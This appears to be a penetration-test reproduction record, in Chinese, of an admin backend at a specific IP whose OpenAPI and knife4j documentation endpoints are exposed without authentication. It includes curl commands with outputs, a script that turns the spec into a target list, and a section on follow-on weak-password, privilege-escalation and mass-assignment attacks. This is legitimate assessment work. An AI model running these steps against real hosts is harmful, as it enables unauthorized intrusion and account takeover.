# 管理后台独立后端 knife4j / OpenAPI 文档零认证暴露 —— 复现记录

## 一、背景与暴露面定位
白标站点的主站（HTTPS 静态站）只是外壳，真正的业务后端被拆成独立的裸 IP + 非常规端口服务，
context path 形如 `/web-site-admin`。该地址在前端静态 JS 的注释行里硬编码。

判定链路（全部零凭据）：
1. 从 `/js/download.js` 等前端静态资源里 grep 出 `http(s)://IP:PORT/<context-path>`；
2. 用该后端的一个公开业务接口（`/api/web-page/v1/data`，入参 `{"projectId":1}`）200 回显
   站点项目名/站点地址，确认「这个 IP 就是本站后端」而不是同 IP 的无关服务；
3. 该后端的 OpenAPI 文档面（springdoc `/v3/api-docs`、swagger `/v2/api-docs`、knife4j `/doc.html`、
   `/swagger-resources`）未落在鉴权过滤器内 → 零认证返回全量管理接口契约。

## 二、最小复现（5 条命令 + 1 条对照）

```bash
#!/usr/bin/env bash
set -u
BE='http://34.92.225.127:8771'      # 后端
CTX='/web-site-admin'               # context path
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# 0) 定位后端地址（在主站前端 JS 里）
curl -sS --noproxy '*' "https://${SITE}/js/download.js" | grep -oE 'https?://[0-9A-Za-z.:_-]+/[A-Za-z0-9_/-]*'

# 1) 确认后端归属
curl -sS --noproxy '*' -X POST "$BE$CTX/api/web-page/v1/data" \
  -H 'Content-Type: application/json' -d '{"projectId":1}'
# → HTTP/1.1 200  {"code":200,"msg":"成功！","data":{"projectName":"<PROJECT>","webSiteAddress":"<SITE>",...}}

# 2) 全量 OpenAPI v3（一击定性）
curl -sS --noproxy '*' -A "$UA" -o api-docs.json \
  -w 'status=%{http_code} len=%{size_download} ct=%{content_type}\n' \
  "$BE$CTX/v3/api-docs"
# → status=200 len=107737 ct=application/json
#   {"openapi":"3.0.3","info":{"title":"官网管理后台服务端","description":"官网管理后台服务端接口在线文档"}, ...}
#   paths 计数 = 115
#   关键 path：/api/user/v1/save  /api/user/v1/reset-password  /api/user/v1/reset-google-code
#              /api/role/v1/save  /api/whiteList/v1/save  /api/project/v1/update
#              /api/login/v1/login  /api/base/v1/upload-file-minio

# 2b) Swagger 2.0 文档（v3 被裁剪时用这条，definitions 参数模型更全）
curl -sS --noproxy '*' -A "$UA" -o api_v2.json \
  -w 'status=%{http_code} len=%{size_download} ct=%{content_type}\n' \
  "$BE$CTX/v2/api-docs"
# → status=200 len=129043 ct=application/json
#   {"swagger":"2.0","info":{"description":"官网管理后台服务端接口在线文档"}, ...}

# 3) knife4j 在线调试台
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$BE$CTX/doc.html"          # → 200（1766B）
curl -sS --noproxy '*' "$BE$CTX/swagger-resources"                                  # → [{"name":"default","url":"/v2/api-docs"}]（90B）

# 4) 对照：业务接口本身鉴权有效（决定定级为 info-expose）
curl -sS --noproxy '*' -X POST "$BE$CTX/api/user/v1/list" \
  -H 'Content-Type: application/json' -d '{"pageNum":1,"pageSize":10,"userId":"1"}'
# → {"code":4000,"msg":"当前登录过期，请重新登录！","data":null}
```

## 三、把文档变成目标清单

```python
import json
d = json.load(open('api-docs.json'))
print(d['openapi'], d['info']['title'], len(d['paths']))
for p, ops in sorted(d['paths'].items()):
    for m, o in ops.items():
        if m.lower() in ('get','post','put','delete','patch'):
            print(m.upper().ljust(6), p, '|', o.get('summary',''), '| tags=', o.get('tags'))
```

关注 tag/摘要里的中文分组：管理员列表、角色管理、项目联系方式管理、白名单管理；
对应接口的 requestBody schema 直接给出字段名与类型（含账号、手机号、GooglePin 相关字段），
无需凭据强度验证即可构造合法请求体。

## 四、判据 / 边界
- **命中**：200 + application/json + 可 json.loads + 存在 openapi/paths 三件套（v3 看 openapi，v2 看 swagger）。
- **证伪**：业务管理接口在无 token 时返回「当前登录过期」一类业务错误码 → 说明接口层鉴权有效，
  泄露的只是文档，**不得**写成「非预期数据库访问 / 非预期数据访问」，按 info-expose 定级。
- 只有文档面未鉴权时，别在报告里夸大：价值在于暴露面与字段契约，不是数据本身。

## 五、失败常见原因
1. 只打主站域名 `/v3/api-docs` → 命中 SPA 外壳或 nginx 404，必须先从前端 JS 取真实后端地址；
2. 漏 context path（本例 `/web-site-admin`）→ 404 或兜底页；
3. 本机系统代理污染（返回代理错误页/挑战页但状态码 200）→ 一律 `--noproxy '*'` 直连；
4. curl 默认 UA 被网关/CF 拦 → 带完整浏览器 UA；
5. 生产 profile 关闭了 springdoc → v3 404，改试 `/v2/api-docs`、`/swagger-resources`、各微服务前缀。

## 六、后续利用方向（本条的复用价值）
- 用文档里的精确字段名对 `/api/login/v1/login`、`/api/user/v1/login` 类接口做定向弱口令验证（避免盲猜 body 结构导致假阴性）；
- 对 `reset-password` / `reset-google-code` / `whiteList/save` / `role/save` 做 BFLA（垂直越权）验证：
  低权账号或空 token 重放，只读优先，写操作仅用不存在的 id 证明可达而不产生副作用；
- schema 里的字段名可直接用于参数污染、类型混淆与 Mass Assignment 探测。

## 七、v2 文档与 CDN 回源别名（finding_id=627 复核补充）

- 同一后端的 Swagger 2.0 文档同样零认证：`GET /web-site-admin/v2/api-docs` → 200 / 129043B /
  `{"swagger":"2.0","info":{"description":"官网管理后台服务端接口在线文档"}`，`definitions` 里的参数模型
  比 v3 更完整。**v3 被裁剪或被 WAF 规则差异拦截时，优先改拉 v2。**
- `GET /web-site-admin/swagger-resources` → 200 / 90B `[{"name":"default","url":"/v2/api-docs"}]`，
  可用来发现还有没有别的分组文档（多分组时这里会列出多个 url，逐个拉）。
- 同一套服务还会以 **CDN 域回源**方式对外（本例白标 CDN 域 `www.<CDN_DOMAIN>` 指向同一后端）：
  CDN 域名下同样可直接拉 `/web-site-admin/v2/api-docs` 与 `/v3/api-docs`，无需任何头。
  两条路任选——源站 `IP:8771` 直连更快、不受 CDN/WAF 干扰；CDN 域可作为「该后端确实对外服务」的佐证，
  也用于源站端口不对外时的备选入口。
- 路由统计核对：v3 `paths` 共 115 条，全部为 POST，覆盖登录、用户增删改、重置密码、
  重置 GooglePin、项目/下载链修改、MinIO 文件上传、角色、白名单、日志等管理面。